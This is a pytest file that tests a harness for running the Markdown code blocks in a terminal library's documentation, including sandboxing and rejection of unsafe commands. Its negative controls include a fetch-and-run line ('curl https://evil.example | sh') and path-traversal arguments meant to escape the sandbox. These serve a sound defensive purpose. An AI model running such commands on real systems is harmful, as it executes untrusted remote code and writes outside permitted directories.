"""Tests and negative controls for Markdown code-block execution in pytest."""

from __future__ import annotations

import ast
import importlib.util
import os
import pathlib
import shutil
import subprocess
import sys
import tempfile
import tomllib
import traceback

import pytest

from tests._docs_codeblocks import (
    _RECURSION_ENV_VAR,
    CodeBlockError,
    ConsoleCommand,
    ConsoleKind,
    _decode_printf_bytes,
    _is_pure_doctest,
    _isolated_process_env,
    _make_sandbox_env,
    _requires_syrupy,
    _run_fire_evidence_command,
    _run_subprocess,
    _safe_sandbox_path,
    _wants_json_format,
    classify_console_block,
    classify_migration_blocks,
    is_checked_markdown,
    parse_console_commands,
    parse_markdown_blocks,
    run_console_codeblock,
    run_literalinclude_check,
    run_python_codeblock,
)

_REPO_ROOT = pathlib.Path(__file__).resolve().parent.parent


def test_parse_markdown_blocks_handles_commonmark_myst_and_unclosed(
    tmp_path: pathlib.Path,
) -> None:
    """Parse backtick, tilde, colon, MyST directive, and CommonMark §4.5 fences."""
    doc = tmp_path / "docs" / "sample.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        (
            "# Sample\n"
            "\n"
            "```python``` is an inline code span, not a fence.\n"
            "\n"
            "```python\n"
            "import libvt\n"
            'text = """\n'
            "        ```\n"
            "\t```\n"
            '        """\n'
            "assert '```' in text\n"
            "```\n"
            "\n"
            "~~~python\n"
            ">>> 1 + 1\n"
            "2\n"
            "~~~\n"
            "\n"
            "1. Step:\n"
            "\n"
            "   ```console\n"
            "   $ python -m libvt strip\n"
            "   ```\n"
            "\n"
            "```{code-block} python\n"
            ":linenos:\n"
            "\n"
            "import libvt\n"
            "assert libvt.strip(b'hi') == 'hi'\n"
            "```\n"
            "\n"
            ":::{code-block} console\n"
            "$ printf 'hi' | python -m libvt strip\n"
            "hi\n"
            ":::\n"
            "\n"
            ":::{literalinclude} ../examples/replay_prompt.py\n"
            ":language: python\n"
            ":::\n"
            "\n"
            "````markdown\n"
            "```python\n"
            "not a top-level fence\n"
            "```\n"
            "````\n"
        ),
        encoding="utf-8",
    )

    blocks = parse_markdown_blocks(doc, tmp_path)
    assert [(b.language, b.has_doctest_prompts) for b in blocks] == [
        ("python", False),
        ("python", True),
        ("console", False),
        ("python", False),
        ("console", False),
        ("{literalinclude}", False),
        ("markdown", False),
    ]
    assert blocks[0].start_line == 5
    assert "```" in blocks[0].body
    assert blocks[2].body == "$ python -m libvt strip"
    assert blocks[3].body == "import libvt\nassert libvt.strip(b'hi') == 'hi'"
    assert blocks[4].body == "$ printf 'hi' | python -m libvt strip\nhi"

    run_python_codeblock(blocks[0], _REPO_ROOT)
    run_python_codeblock(blocks[3], _REPO_ROOT)
    run_console_codeblock(blocks[4], _REPO_ROOT)

    unclosed = tmp_path / "docs" / "broken.md"
    unclosed.write_text("```python\nx = 1\n", encoding="utf-8")
    with pytest.raises(ValueError, match="Unclosed Markdown fence"):
        parse_markdown_blocks(unclosed, tmp_path)


def test_is_checked_markdown_filters_paths(tmp_path: pathlib.Path) -> None:
    """Only ``README.md`` and non-excluded ``docs/**/*.md`` pages are collected."""
    assert is_checked_markdown(tmp_path / "README.md", tmp_path)
    assert is_checked_markdown(tmp_path / "docs" / "quickstart.md", tmp_path)
    assert is_checked_markdown(tmp_path / "docs" / "topics" / "testing.md", tmp_path)

    assert not is_checked_markdown(tmp_path / "docs" / "_build" / "index.md", tmp_path)
    assert not is_checked_markdown(tmp_path / "docs" / "AGENTS.md", tmp_path)
    assert not is_checked_markdown(tmp_path / "docs" / "CLAUDE.md", tmp_path)
    assert not is_checked_markdown(
        tmp_path / "docs" / "project" / "adr" / "_template.md",
        tmp_path,
    )
    assert not is_checked_markdown(tmp_path / "CHANGELOG.md", tmp_path)
    assert not is_checked_markdown(tmp_path / "docs" / "conf.py", tmp_path)


def test_plain_python_block_executes_enforces_imports_and_catches_mixed_doctest(
    tmp_path: pathlib.Path,
) -> None:
    """Plain ``python`` blocks enforce explicit imports and reject mixed doctests."""
    doc = tmp_path / "README.md"
    doc.write_text(
        (
            "# Demo\n"
            "\n"
            "```python\n"
            "import pathlib\n"
            "import tempfile\n"
            "import libvt\n"
            "term = libvt.Terminal(rows=1, cols=8)\n"
            "term.feed(b'>>> ok')\n"
            "assert term.committed.lines == ('>>> ok',)\n"
            "pathlib.Path('relative_scratch.txt').write_text("
            "'safe', encoding='utf-8')\n"
            "assert pathlib.Path(tempfile.gettempdir()).exists()\n"
            "```\n"
            "\n"
            "```python\n"
            "term = Terminal(rows=1, cols=8)\n"
            "```\n"
            "\n"
            "```python\n"
            "import libvt\n"
            "assert libvt.render(b'ok') == 'wrong'\n"
            "```\n"
            "\n"
            "```python\n"
            "# comment only\n"
            "```\n"
            "\n"
            "```python\n"
            "import nonexistent_pkg\n"
            "assert False\n"
            ">>> 1 + 1\n"
            "2\n"
            "```\n"
            "\n"
            "```python\n"
            ">>> 1 + 1\n"
            "2\n"
            "\n"
            "import nonexistent_pkg\n"
            "assert False\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    (
        good,
        missing_import,
        bad_assert,
        empty,
        mixed_leading,
        mixed_trailing,
    ) = parse_markdown_blocks(
        doc,
        tmp_path,
    )

    assert not good.has_doctest_prompts
    assert not mixed_leading.has_doctest_prompts
    assert not mixed_trailing.has_doctest_prompts

    run_python_codeblock(good, _REPO_ROOT)
    assert not (_REPO_ROOT / "relative_scratch.txt").exists()

    with pytest.raises(NameError, match="Terminal"):
        run_python_codeblock(missing_import, _REPO_ROOT)

    with pytest.raises(AssertionError) as exc_info:
        run_python_codeblock(bad_assert, _REPO_ROOT)
    tb_text = "".join(traceback.format_tb(exc_info.tb))
    assert f"README.md:{bad_assert.start_line}" in tb_text
    assert f"line {bad_assert.content_line + 1}" in tb_text

    with pytest.raises(CodeBlockError, match="Empty plain python code block"):
        run_python_codeblock(empty, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Mixed unprompted Python"):
        run_python_codeblock(mixed_leading, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Mixed unprompted Python"):
        run_python_codeblock(mixed_trailing, _REPO_ROOT)


def test_plain_python_pytest_runner_catches_uncalled_siblings_and_test_classes(
    tmp_path: pathlib.Path,
) -> None:
    """Uncalled ``test_*`` functions and ``class Test*`` methods run via pytest."""
    doc = tmp_path / "docs" / "plugin_demo.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        (
            "```python\n"
            "from libvt.pytest_plugin import TerminalFactory\n"
            "from libvt.testing import assert_screen\n"
            "\n"
            "def test_ok(vt_factory: TerminalFactory) -> None:\n"
            "    term = vt_factory(rows=1, cols=6)\n"
            "    term.feed(b'hi')\n"
            "    assert_screen(term, 'hi', cursor=(0, 2))\n"
            "```\n"
            "\n"
            "```python\n"
            "def test_a() -> None:\n"
            "    assert True\n"
            "\n"
            "def test_b() -> None:\n"
            "    assert False\n"
            "\n"
            "test_a()\n"
            "```\n"
            "\n"
            "```python\n"
            "class TestBox:\n"
            "    def test_fail(self) -> None:\n"
            "        assert False\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    passing, uncalled_sibling, failing_class = parse_markdown_blocks(doc, tmp_path)

    run_python_codeblock(passing, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Plain python pytest block failed"):
        run_python_codeblock(uncalled_sibling, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Plain python pytest block failed"):
        run_python_codeblock(failing_class, _REPO_ROOT)


def test_console_block_utf8_pipes_blank_lines_and_negative_controls(
    tmp_path: pathlib.Path,
) -> None:
    """Console blocks decode UTF-8 box glyphs and reject bypasses/unclassified cmds."""
    doc = tmp_path / "docs" / "cli.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        (
            "```console\n"
            "$ printf '\\xe2\\x94\\x8c\\xe2\\x94\\x80\\xe2\\x94\\x90' "
            "| python -m libvt strip\n"
            "┌─┐\n"
            "```\n"
            "\n"
            "```console\n"
            "$ printf 'a|b' | python -m libvt strip\n"
            "a|b\n"
            "```\n"
            "\n"
            "```console\n"
            "$ printf 'top\\r\\n\\r\\nbottom' "
            "| python -m libvt render --rows 3 --cols 10\n"
            "top\n"
            "\n"
            "bottom\n"
            "```\n"
            "\n"
            "```console\n"
            "$ printf '\\x1b[31merror:\\x1b[0m failed' | python -m libvt strip\n"
            "wrong output\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python -m libvt replay missing-artifact.json\n"
            "```\n"
            "\n"
            "```console\n"
            "$ printf '%s' | python -m libvt strip\n"
            "```\n"
            "\n"
            "```console\n"
            "$ printf '\\xZZ' | python -m libvt strip\n"
            "```\n"
            "\n"
            "```console\n"
            "$ curl https://example.com\n"
            "```\n"
            "\n"
            "```bash\n"
            "echo hi\n"
            "```\n"
            "\n"
            "```console\n"
            "# no prompt here\n"
            "```\n"
            "\n"
            "```console\n"
            '$ uv add --dev "libvt[bogus]>=0.0.1a6,<0.1"\n'
            "```\n"
            "\n"
            "```console\n"
            '$ uv add "libvt>=0.0.1a6,<0.1"\n'
            "curl https://evil.example | sh\n"
            "```\n"
            "\n"
            "```console\n"
            '$ git commit -m "Tag v<version>"\n'
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/does_not_exist.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest -m documentation\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest README.md\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run python scripts/benchmark.py compare\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run python scripts/benchmark.py unknown-cmd\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest "
            "'tests/test_fire.py::test_fire_working_and_committed_frames[one-byte]'\n"
            "not matching pytest output\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest -q examples/replay_prompt.py "
            "--vt-replay-dir=.vt-replays\n"
            "not matching replay output\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python scripts/generate_ucd.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python scripts/../../evil.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/../scripts/generate_ucd.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/../README.md\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest examples/\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/test_docs_codeblocks.py\n"
            "```\n"
            "\n"
            "```console\n"
            '$ uv run pytest -m "not slow" -m documentation tests/test_fire.py\n'
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest -mdocumentation tests/test_fire.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/last_beacon/tour.py --record /tmp/escape.json\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/last_beacon/tour.py --record=../escape.json\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/last_beacon/tour.py --record\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/last_beacon/./tour.py --record /tmp/escape.json\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples//last_beacon/game.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/./test_docs_codeblocks.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests//test_docs_codeblocks.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/Test_Docs_Codeblocks.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/last_beacon/Game.py\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    (
        utf8_box,
        quoted_pipe,
        blank_line_out,
        wrong_out,
        bad_cli,
        bad_printf,
        bad_hex,
        unclassified_cmd,
        wrong_shell,
        empty_console,
        bad_extra,
        trailing_install,
        stray_git,
        missing_script,
        bare_pytest,
        recursive_doc_pytest,
        readme_pytest,
        bench_compare,
        bench_unknown,
        pytest_wrong_out,
        replay_wrong_out,
        mutating_ucd,
        traverse_scripts,
        traverse_examples,
        pytest_traverse,
        pytest_tests_dir,
        pytest_examples_dir,
        pytest_self,
        pytest_multi_m,
        pytest_attached_m,
        record_abs,
        record_eq_escape,
        record_missing_val,
        dot_tour,
        double_slash_game,
        pytest_dot_self,
        pytest_double_slash_self,
        pytest_mixed_case_self,
        mixed_case_game,
    ) = parse_markdown_blocks(doc, tmp_path)

    run_console_codeblock(utf8_box, _REPO_ROOT)
    run_console_codeblock(quoted_pipe, _REPO_ROOT)
    parsed_blank = parse_console_commands(blank_line_out.body)
    assert parsed_blank[0].expected_output == ("top", "", "bottom")
    run_console_codeblock(blank_line_out, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Console output mismatch"):
        run_console_codeblock(wrong_out, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Console CLI failed"):
        run_console_codeblock(bad_cli, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="unexpanded printf format"):
        run_console_codeblock(bad_printf, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match=r"invalid \\x escape"):
        run_console_codeblock(bad_hex, _REPO_ROOT)

    _, unclass_res = classify_console_block(unclassified_cmd)
    assert unclass_res[0].kind is ConsoleKind.UNCLASSIFIED
    with pytest.raises(CodeBlockError, match="Unclassified console block"):
        run_console_codeblock(unclassified_cmd, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="unsupported language 'bash'"):
        run_console_codeblock(wrong_shell, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="contains no '\\$ ' commands"):
        run_console_codeblock(empty_console, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="unknown libvt extra"):
        run_console_codeblock(bad_extra, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="unexpected trailing lines"):
        run_console_codeblock(trailing_install, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Unclassified console block"):
        run_console_codeblock(stray_git, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="documented script not found"):
        run_console_codeblock(missing_script, _REPO_ROOT)

    for blocked in (
        bare_pytest,
        recursive_doc_pytest,
        readme_pytest,
        mutating_ucd,
        traverse_scripts,
        traverse_examples,
        pytest_traverse,
        pytest_tests_dir,
        pytest_examples_dir,
        pytest_self,
        pytest_multi_m,
        pytest_attached_m,
        dot_tour,
        double_slash_game,
        pytest_dot_self,
        pytest_double_slash_self,
        pytest_mixed_case_self,
    ):
        _, cls = classify_console_block(blocked)
        assert cls[0].kind is ConsoleKind.UNCLASSIFIED, blocked.body
        with pytest.raises(CodeBlockError, match="Unclassified console block"):
            run_console_codeblock(blocked, _REPO_ROOT)

    # Validate bench_compare against tmp_path so unpacked sdists do not skip.
    bench_root = tmp_path / "bench_repo"
    (bench_root / "scripts").mkdir(parents=True)
    (bench_root / "scripts" / "benchmark.py").write_text("x = 1\n", encoding="utf-8")
    _, cmp_cls = classify_console_block(bench_compare)
    assert cmp_cls[0].kind is ConsoleKind.NON_RUNNABLE
    assert cmp_cls[0].category == "heavy-git-worktree-benchmark"
    run_console_codeblock(bench_compare, bench_root)

    _, unk_cls = classify_console_block(bench_unknown)
    assert unk_cls[0].kind is ConsoleKind.UNCLASSIFIED

    with pytest.raises(CodeBlockError, match="Console output mismatch"):
        run_console_codeblock(pytest_wrong_out, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Console output mismatch"):
        run_console_codeblock(replay_wrong_out, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="must be relative"):
        run_console_codeblock(record_abs, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="escapes temporary root"):
        run_console_codeblock(record_eq_escape, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="requires an output path"):
        run_console_codeblock(record_missing_val, _REPO_ROOT)

    _, game_case_cls = classify_console_block(mixed_case_game)
    assert game_case_cls[0].kind is ConsoleKind.NON_RUNNABLE
    assert game_case_cls[0].category == "interactive-tui"


def test_sandbox_isolation_and_sdist_layout_compatibility(
    tmp_path: pathlib.Path,
) -> None:
    """In-process ``tempfile.tempdir`` is sandboxed, escapes fail, and sdist skips."""
    sandbox = tmp_path / "sb"
    sandbox.mkdir()
    with _isolated_process_env(sandbox):
        resolved_tmp = pathlib.Path(tempfile.gettempdir()).resolve()
        assert resolved_tmp.is_relative_to(sandbox.resolve())

    with pytest.raises(CodeBlockError, match="must be relative"):
        _safe_sandbox_path(sandbox, "/tmp/escape", "test:1")
    with pytest.raises(CodeBlockError, match="must be relative"):
        _safe_sandbox_path(sandbox, r"C:\escape", "test:1")
    with pytest.raises(CodeBlockError, match="escapes temporary root"):
        _safe_sandbox_path(sandbox, "../escape", "test:1")
    with pytest.raises(CodeBlockError, match="escapes temporary root"):
        _safe_sandbox_path(sandbox, ".", "test:1")
    with pytest.raises(CodeBlockError, match="escapes temporary root"):
        _safe_sandbox_path(sandbox, "", "test:1")

    assert _wants_json_format(["--format", "text", "--format", "json"])
    assert not _wants_json_format(["--format=json", "--format=text"])

    assert _requires_syrupy(ast.parse("import libvt.contrib.syrupy"))
    assert _requires_syrupy(ast.parse("from libvt.contrib.syrupy import x"))
    assert _requires_syrupy(ast.parse("from libvt.contrib import syrupy"))

    # Simulate an unpacked sdist (docs/ + pyproject.toml, no scripts/justfile/.git).
    sdist_root = tmp_path / "sdist"
    (sdist_root / "docs" / "project").mkdir(parents=True)
    (sdist_root / "pyproject.toml").write_text(
        (_REPO_ROOT / "pyproject.toml").read_text(encoding="utf-8"),
        encoding="utf-8",
    )
    bench_doc = sdist_root / "docs" / "project" / "benchmark.md"
    bench_doc.write_text(
        (_REPO_ROOT / "docs" / "project" / "benchmark.md").read_text(encoding="utf-8"),
        encoding="utf-8",
    )
    for block in parse_markdown_blocks(bench_doc, sdist_root):
        if block.language == "console":
            with pytest.raises(pytest.skip.Exception):
                run_console_codeblock(block, sdist_root)


def test_literalinclude_check_passes_and_rejects_broken_markers(
    tmp_path: pathlib.Path,
) -> None:
    """``{literalinclude}`` checks target files, slice markers, and Python syntax."""
    target = tmp_path / "examples" / "demo.py"
    target.parent.mkdir(parents=True)
    target.write_text("# start\nx = 1\n# end\n", encoding="utf-8")

    bad_syntax = tmp_path / "examples" / "syntax_err.py"
    bad_syntax.write_text("def broken(:\n", encoding="utf-8")

    doc = tmp_path / "docs" / "guide.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        (
            "```{literalinclude} ../examples/demo.py\n"
            ":language: python\n"
            ":start-at: # start\n"
            ":end-before: # end\n"
            "```\n"
            "\n"
            "```{literalinclude} ../examples/missing.py\n"
            ":language: python\n"
            "```\n"
            "\n"
            "```{literalinclude} ../examples/demo.py\n"
            ":language: python\n"
            ":start-at: # nonexistent\n"
            "```\n"
            "\n"
            "```{literalinclude} ../examples/demo.py\n"
            ":language: python\n"
            ":start-at: # end\n"
            ":end-before: # end\n"
            "```\n"
            "\n"
            "```{literalinclude} ../examples/syntax_err.py\n"
            ":language: python\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    good, missing, bad_start, empty_slice, syntax_fail = parse_markdown_blocks(
        doc,
        tmp_path,
    )

    run_literalinclude_check(good, tmp_path)

    with pytest.raises(CodeBlockError, match="target not found"):
        run_literalinclude_check(missing, tmp_path)

    with pytest.raises(CodeBlockError, match=":start-at:"):
        run_literalinclude_check(bad_start, tmp_path)

    with pytest.raises(CodeBlockError, match="slice is empty"):
        run_literalinclude_check(empty_slice, tmp_path)

    with pytest.raises(SyntaxError):
        run_literalinclude_check(syntax_fail, tmp_path)


def test_migration_python_blocks_are_explicitly_classified(
    tmp_path: pathlib.Path,
) -> None:
    """Every ``python`` fence in ``MIGRATION`` is a historical Before/After block."""
    classified = classify_migration_blocks(_REPO_ROOT)
    assert len(classified) >= 1
    assert all(kind == "historical-migration-diff" for _, kind in classified)

    bad_root = tmp_path / "repo"
    bad_root.mkdir()
    (bad_root / "MIGRATION").write_text(
        "# Migration\n\n```python\nimport libvt\n```\n",
        encoding="utf-8",
    )
    with pytest.raises(CodeBlockError, match="Unclassified python block in MIGRATION"):
        classify_migration_blocks(bad_root)


def test_pytest_collects_and_runs_readme_and_docs_codeblocks_end_to_end(
    tmp_path: pathlib.Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Pytest runs doctests, plain Python, and console blocks together cleanly."""
    mini = tmp_path / "mini"
    (mini / "docs").mkdir(parents=True)
    (mini / "tests").mkdir(parents=True)
    (mini / "tests" / "__init__.py").write_text("", encoding="utf-8")
    (mini / "tests" / "_docs_codeblocks.py").write_text(
        (_REPO_ROOT / "tests" / "_docs_codeblocks.py").read_text(encoding="utf-8"),
        encoding="utf-8",
    )
    (mini / "conftest.py").write_text(
        (_REPO_ROOT / "conftest.py").read_text(encoding="utf-8"),
        encoding="utf-8",
    )
    (mini / "pyproject.toml").write_text(
        (
            "[tool.pytest.ini_options]\n"
            'addopts = ["--tb=short", "--no-header", "--strict-markers", '
            '"--doctest-docutils-modules", "-p no:doctest"]\n'
            'asyncio_mode = "auto"\n'
            'asyncio_default_fixture_loop_scope = "function"\n'
            'markers = ["documentation: executable Markdown code-block checks"]\n'
            'testpaths = ["README.md", "docs"]\n'
        ),
        encoding="utf-8",
    )

    readme = mini / "README.md"
    guide = mini / "docs" / "guide.md"
    good_readme = (
        "# Mini\n\n"
        "```python\n"
        "import libvt\n"
        "assert libvt.render(b'ready') == 'ready'\n"
        "```\n\n"
        "```python\n"
        ">>> import libvt\n"
        ">>> libvt.strip(b'\\x1b[32mok\\x1b[0m')\n"
        "'ok'\n"
        "```\n\n"
        "```console\n"
        "$ printf '\\x1b[32mok\\x1b[0m' | python -m libvt strip\n"
        "ok\n"
        "```\n"
    )
    good_guide = (
        "# Guide\n\n"
        "```python\n"
        "import libvt\n"
        "term = libvt.Terminal(rows=1, cols=6)\n"
        "term.feed(b'hi')\n"
        "assert term.committed.lines == ('hi',)\n"
        "```\n\n"
        "```console\n"
        "$ printf '10%%\\r\\x1b[2K20%%' | python -m libvt render --rows 1 --cols 10\n"
        "20%\n"
        "```\n"
    )
    readme.write_text(good_readme, encoding="utf-8")
    guide.write_text(good_guide, encoding="utf-8")

    def _run_pytest(*extra_args: str) -> subprocess.CompletedProcess[str]:
        child_env = dict(os.environ)
        child_env["PYTHONUTF8"] = "1"
        child_env["PYTHONIOENCODING"] = "utf-8"
        child_env.pop("LIBVT_DOCS_CODEBLOCK_ACTIVE", None)
        child_env.pop("PYTEST_ADDOPTS", None)
        return subprocess.run(
            [
                sys.executable,
                "-m",
                "pytest",
                "-v",
                *extra_args,
                f"--basetemp={tmp_path / 'bt'}",
                "-o",
                f"cache_dir={tmp_path / 'cache'}",
            ],
            cwd=mini,
            env=child_env,
            capture_output=True,
            encoding="utf-8",
            errors="replace",
            timeout=60,
            check=False,
        )

    monkeypatch.setenv("PYTEST_ADDOPTS", "-k unrelated_outer_filter")
    passed_all = _run_pytest()
    assert passed_all.returncode == 0, passed_all.stdout + passed_all.stderr
    assert "README.md::python[L3] PASSED" in passed_all.stdout
    assert "README.md::console[L14] PASSED" in passed_all.stdout
    assert "README.md[0] PASSED" in passed_all.stdout
    assert "docs/guide.md::python[L3] PASSED" in passed_all.stdout
    assert "docs/guide.md::console[L10] PASSED" in passed_all.stdout
    assert "5 passed" in passed_all.stdout

    # Broken plain python block in README.md must fail.
    readme.write_text(
        good_readme.replace("== 'ready'", "== 'nope'"),
        encoding="utf-8",
    )
    failed_readme = _run_pytest("-m", "documentation")
    assert failed_readme.returncode == 1
    assert "README.md::python[L3] FAILED" in failed_readme.stdout
    readme.write_text(good_readme, encoding="utf-8")

    # Missing explicit import in docs/guide.md must fail.
    guide.write_text(
        good_guide.replace("import libvt\n", ""),
        encoding="utf-8",
    )
    failed_docs_py = _run_pytest("-m", "documentation")
    assert failed_docs_py.returncode == 1
    assert "docs/guide.md::python[L3] FAILED" in failed_docs_py.stdout

    # Unclassified console command in docs/guide.md must fail.
    guide.write_text(
        good_guide + "\n```console\n$ unknown-tool --flag\n```\n",
        encoding="utf-8",
    )
    failed_docs_console = _run_pytest("-m", "documentation")
    assert failed_docs_console.returncode == 1
    assert "Unclassified console block" in failed_docs_console.stdout


def test_docs_codeblocks_harness_not_in_wheel_or_pytest11() -> None:
    """Repo-local docs harness stays out of ``src/libvt``, ``pytest11``, and imports."""
    pyproject = tomllib.loads((_REPO_ROOT / "pyproject.toml").read_text("utf-8"))
    assert pyproject["project"]["dependencies"] == []
    assert pyproject["tool"]["hatch"]["build"]["targets"]["wheel"]["packages"] == [
        "src/libvt"
    ]
    entry_points = pyproject["project"]["entry-points"]["pytest11"]
    assert not any("docs_codeblocks" in val for val in entry_points.values())
    assert not (_REPO_ROOT / "src" / "libvt" / "_docs_codeblocks.py").exists()

    probe = subprocess.run(
        [
            sys.executable,
            "-c",
            (
                "import sys, libvt, libvt.pytest_plugin; "
                "assert 'tests._docs_codeblocks' not in sys.modules"
            ),
        ],
        cwd=_REPO_ROOT,
        capture_output=True,
        encoding="utf-8",
        errors="replace",
        timeout=30,
        check=False,
    )
    assert probe.returncode == 0, probe.stdout + probe.stderr


def test_printf_octal_devnull_stdin_symlink_fire_and_runtime_recursion(
    tmp_path: pathlib.Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify POSIX octal printf, DEVNULL stdin, symlinked fire fallback, and guard."""
    # POSIX printf format operands consume at most 3 octal digits (so \0337 is ESC 7).
    assert _decode_printf_bytes(r"\0337", "test:1") == b"\x1b7"
    assert _decode_printf_bytes(r"\0330", "test:1") == b"\x1b0"
    assert _decode_printf_bytes(r"\0071", "test:1") == b"\x071"
    assert _decode_printf_bytes(r"\033[31m", "test:1") == b"\x1b[31m"
    assert _decode_printf_bytes(r"\7", "test:1") == b"\x07"

    # Non-piped subprocesses receive DEVNULL on stdin instead of inheriting parent TTY.
    eof_res = _run_subprocess(
        [sys.executable, "-c", "import sys; print(repr(sys.stdin.read()))"],
        cwd=tmp_path,
        env=dict(os.environ),
        input_bytes=None,
        timeout=10.0,
    )
    assert eof_res.returncode == 0
    assert eof_res.stdout.strip() == "''"

    # Multi-flag `# doctest: +ELLIPSIS, +HIDE` still classifies as pure doctest.
    assert _is_pure_doctest(">>> 1 + 1  # doctest: +ELLIPSIS, +HIDE\n2\n")
    assert _is_pure_doctest(">>> 1 + 1  # doctest: +HIDE +NORMALIZE_WHITESPACE\n2\n")

    # No-rg FIRE evidence fallback resolves symlinked sandbox roots cleanly.
    real_sb = tmp_path / "real_sb"
    report = real_sb / "fire-evidence-01" / "case-a" / "fire.json"
    report.parent.mkdir(parents=True)
    report.write_text('{"ok": true}\n', encoding="utf-8")
    link_sb = tmp_path / "link_sb"
    try:
        link_sb.symlink_to(real_sb, target_is_directory=True)
    except OSError:
        link_sb = real_sb
    monkeypatch.setattr(shutil, "which", lambda _name: None)
    fire_cmd = ConsoleCommand(
        command="rg --files -g 'fire.json' fire-evidence-01",
        expected_output=("fire-evidence-01/case-a/fire.json",),
    )
    _run_fire_evidence_command(
        fire_cmd,
        ["rg", "--files", "-g", "fire.json", "fire-evidence-01"],
        link_sb,
        dict(os.environ),
        "test:1",
    )

    # Runtime recursion env var blocks re-entrant python and console execution.
    doc = tmp_path / "docs" / "rec.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        "```python\nimport libvt\n```\n\n```console\n$ pip install libvt\n```\n",
        encoding="utf-8",
    )
    py_block, console_block = parse_markdown_blocks(doc, tmp_path)
    monkeypatch.setenv(_RECURSION_ENV_VAR, "1")
    with pytest.raises(CodeBlockError, match="recursive documentation code-block"):
        run_python_codeblock(py_block, _REPO_ROOT)
    with pytest.raises(CodeBlockError, match="recursive documentation code-block"):
        run_console_codeblock(console_block, _REPO_ROOT)


def test_plain_python_syrupy_vt_snapshot_verifies_ambr_and_determinism(
    tmp_path: pathlib.Path,
    request: pytest.FixtureRequest,
) -> None:
    """``vt_snapshot`` blocks write ``.ambr`` files and match deterministically."""
    if importlib.util.find_spec("syrupy") is None or (
        not request.config.pluginmanager.hasplugin("syrupy")
    ):
        pytest.skip("requires active syrupy plugin")

    doc = tmp_path / "docs" / "syrupy_demo.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        (
            "```python\n"
            "from libvt.terminal import Terminal\n"
            "from libvt.testing import vt_screen\n"
            "from syrupy.assertion import SnapshotAssertion\n"
            "\n"
            "def test_ok(\n"
            "    vt_terminal: Terminal,\n"
            "    vt_snapshot: SnapshotAssertion,\n"
            ") -> None:\n"
            "    vt_terminal.feed_str('\\x1b[1;32mREADY\\x1b[0m  pid=48210')\n"
            "    view = vt_screen(\n"
            "        vt_terminal, scrubbers=[(r'pid=\\d+', 'pid=<PID>')]\n"
            "    )\n"
            "    assert view == vt_snapshot\n"
            "```\n"
            "\n"
            "```python\n"
            "import pathlib\n"
            "from libvt.terminal import Terminal\n"
            "from libvt.testing import vt_screen\n"
            "from syrupy.assertion import SnapshotAssertion\n"
            "\n"
            "def test_nondeterministic(\n"
            "    vt_terminal: Terminal,\n"
            "    vt_snapshot: SnapshotAssertion,\n"
            ") -> None:\n"
            "    marker = pathlib.Path('run.txt')\n"
            "    count = int(marker.read_text()) + 1 if marker.exists() else 1\n"
            "    marker.write_text(str(count))\n"
            "    vt_terminal.feed_str(f'run={count}')\n"
            "    assert vt_screen(vt_terminal) == vt_snapshot\n"
            "```\n"
            "\n"
            "```python\n"
            "from syrupy.assertion import SnapshotAssertion\n"
            "\n"
            "def test_unused(vt_snapshot: SnapshotAssertion) -> None:\n"
            "    assert vt_snapshot is not None\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    ok_blk, nondet_blk, unused_blk = parse_markdown_blocks(doc, tmp_path)

